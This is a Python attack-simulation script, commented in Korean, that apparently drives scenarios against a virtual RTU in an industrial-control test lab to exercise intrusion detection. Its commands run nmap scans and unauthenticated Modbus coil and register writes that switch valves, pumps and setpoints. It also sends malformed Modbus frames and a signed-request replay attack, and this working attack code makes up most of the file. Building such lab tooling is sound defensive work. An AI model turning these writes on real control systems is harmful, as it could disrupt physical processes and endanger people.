#!/usr/bin/env python3
"""공격 도구 (공격자 · 침해된 PC 컨테이너 안에서 실행). 이 시험망 안에서만 쓴다 - 대상은 시험망의 가상 RTU 뿐이다.

  attack.py connect HOST PORT              연결이 되는가 (방화벽 확인)
  attack.py scan HOST [PORTS]              nmap 으로 포트 스캔 (기본 20-120,443,502,1883,8000)
  attack.py read HOST                      Modbus 읽기 (수위 · 모터 · 상태 비트 · 코일 · 설정값)
  attack.py write-coil HOST ADDR 0|1       무인증 코일 쓰기 (FC05)   코일 0 밸브 · 1 펌프 · 2 수동 모드
  attack.py write-coil-read HOST ADDR 0|1  쓰고 같은 연결로 바로 코일을 읽는다 (서버 자동 대응이 되돌리기 전의 상태 - 사이드카 SC6)
  attack.py write-reg HOST ADDR VALUE      무인증 홀딩 레지스터 쓰기 (FC06)   0 수위 상한 · 1 수위 하한
  attack.py poll HOST N                    입력 레지스터를 N 번 빠르게 읽는다 (비정상 폴링 · 정찰 감시 흉내)
  attack.py inject HOST                    형식이 잘못된 Modbus 요청 3개 (프로토콜 번호 · MBAP 길이 · 표준 밖 함수 코드 90) - 명령 주입 흉내
  attack.py replay SERVER SITE TOKEN SECRET   '가로챈' 서명 요청을 그대로 두 번 보낸다 (재전송 공격)
결과는 한 줄 JSON 으로 출력한다 (시나리오 실행기가 읽는다).
"""
import hashlib
import hmac
import json
import os
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request


def out(**kw):
    print(json.dumps(kw, ensure_ascii=False))


def modbus(host):
    from pymodbus.client import ModbusTcpClient
    c = ModbusTcpClient(host, port=int(os.environ.get("MODBUS_PORT", "502")), timeout=3)           # 사이드카 시험에서는 MODBUS_PORT=5021
    if not c.connect():
        out(ok=False, error="연결 실패")
        sys.exit(0)
    return c


def main():
    cmd, a = sys.argv[1], sys.argv[2:]
    if cmd == "connect":
        try:
            socket.create_connection((a[0], int(a[1])), timeout=3).close()
            out(reachable=True)
        except OSError as e:
            out(reachable=False, error=type(e).__name__)
    elif cmd == "scan":
        ports = a[1] if len(a) > 1 else "20-120,443,502,1883,8000"
        t0 = time.time()
        r = subprocess.run(["nmap", "-Pn", "-n", "-T4", "--max-retries", "0", "--host-timeout", "30s", "-p", ports, a[0]],
                           capture_output=True, text=True)
        open_ports = [l.split("/")[0] for l in r.stdout.splitlines() if "/tcp" in l and " open " in l]
        filtered = sum(1 for l in r.stdout.splitlines() if "/tcp" in l and "filtered" in l)
        out(tool="nmap", seconds=round(time.time() - t0, 1), open=open_ports, filtered=filtered, rc=r.returncode)
    elif cmd == "read":
        c = modbus(a[0])
        ir = c.read_input_registers(0, 3, slave=1)
        co = c.read_coils(0, 3, slave=1)
        hr = c.read_holding_registers(0, 2, slave=1)
        if ir.isError():
            out(ok=False, error=str(ir))
        else:
            out(ok=True, level=ir.registers[0], motor=ir.registers[1] / 10, bits=ir.registers[2],
                coils=[bool(b) for b in co.bits[:3]], setpoints=list(hr.registers))
    elif cmd == "write-coil":
        r = modbus(a[0]).write_coil(int(a[1]), bool(int(a[2])), slave=1)
        out(ok=not r.isError(), response=str(r)[:80])
    elif cmd == "write-coil-read":
        c = modbus(a[0])
        r = c.write_coil(int(a[1]), bool(int(a[2])), slave=1)
        co = c.read_coils(0, 3, slave=1)
        out(ok=not r.isError(), response=str(r)[:80], coils=None if co.isError() else list(co.bits[:3]))
    elif cmd == "write-reg":
        r = modbus(a[0]).write_register(int(a[1]), int(a[2]), slave=1)
        out(ok=not r.isError(), response=str(r)[:80])
    elif cmd == "poll":
        c, t0, ok = modbus(a[0]), time.time(), 0
        for _ in range(int(a[1])):
            ok += not c.read_input_registers(0, 5, slave=1).isError()
        out(ok=ok > 0, reads=ok, seconds=round(time.time() - t0, 2))
    elif cmd == "inject":
        good = bytes.fromhex("0007" "0000" "0006" "01" "06" "0000" "00aa")      # 정상 FC06 (상한 170) 을 바탕으로
        frames = {"proto": good[:2] + bytes([0, 7]) + good[4:],          # 프로토콜 번호 7 (Modbus 는 0)
                  "len": good[:4] + bytes([0, 64]) + good[6:],           # MBAP 길이 64 (실제 6)
                  "fc90": good[:7] + bytes([90]) + good[8:]}             # 표준에 없는 함수 코드 90
        sent = {}
        for name, f in frames.items():
            try:
                s = socket.create_connection((a[0], int(os.environ.get("MODBUS_PORT", "502"))), timeout=3)
                s.sendall(f)
                s.settimeout(1.0)
                try:
                    sent[name] = s.recv(64).hex() or "closed"
                except OSError:
                    sent[name] = "no reply"
                s.close()
            except OSError as e:
                sent[name] = type(e).__name__
            time.sleep(0.2)
        out(ok=True, frames=sent)
    elif cmd == "replay":
        server, site, token, secret = a
        body = json.dumps({"events": [{"t": 0, "type": "FAIL", "detail": "1/5 in 60s"}]}).encode()
        # 일련번호는 '지금'보다 조금만 앞으로 (+2초). 예전 +5,000,000(약 83분)은 실제 IDS 장치의 다음 83분 보고를 전부
        # 재전송(409)으로 거부되게 만들었다 - E2 뒤에 도는 시험 · 수동 확인이 조용히 깨짐 (2026-12-08 발견)
        ts, seq = int(time.time()), int(time.time() * 1000) + 2_000
        sig = hmac.new(secret.encode(), f"{ts}\n{seq}\n".encode() + body, hashlib.sha256).hexdigest()
        codes = []
        for _ in range(2):                                       # 같은 요청을 그대로 두 번
            req = urllib.request.Request(f"{server}/api/v1/sites/{site}/events", data=body, method="POST", headers={
                "Authorization": f"Bearer {token}", "X-Timestamp": str(ts), "X-Seq": str(seq), "X-Signature": sig, "Content-Type": "application/json"})
            try:
                codes.append(urllib.request.urlopen(req, timeout=5).status)
            except urllib.error.HTTPError as e:
                codes.append(e.code)
        out(codes=codes)
    else:
        out(error="모르는 명령")


if __name__ == "__main__":
    main()
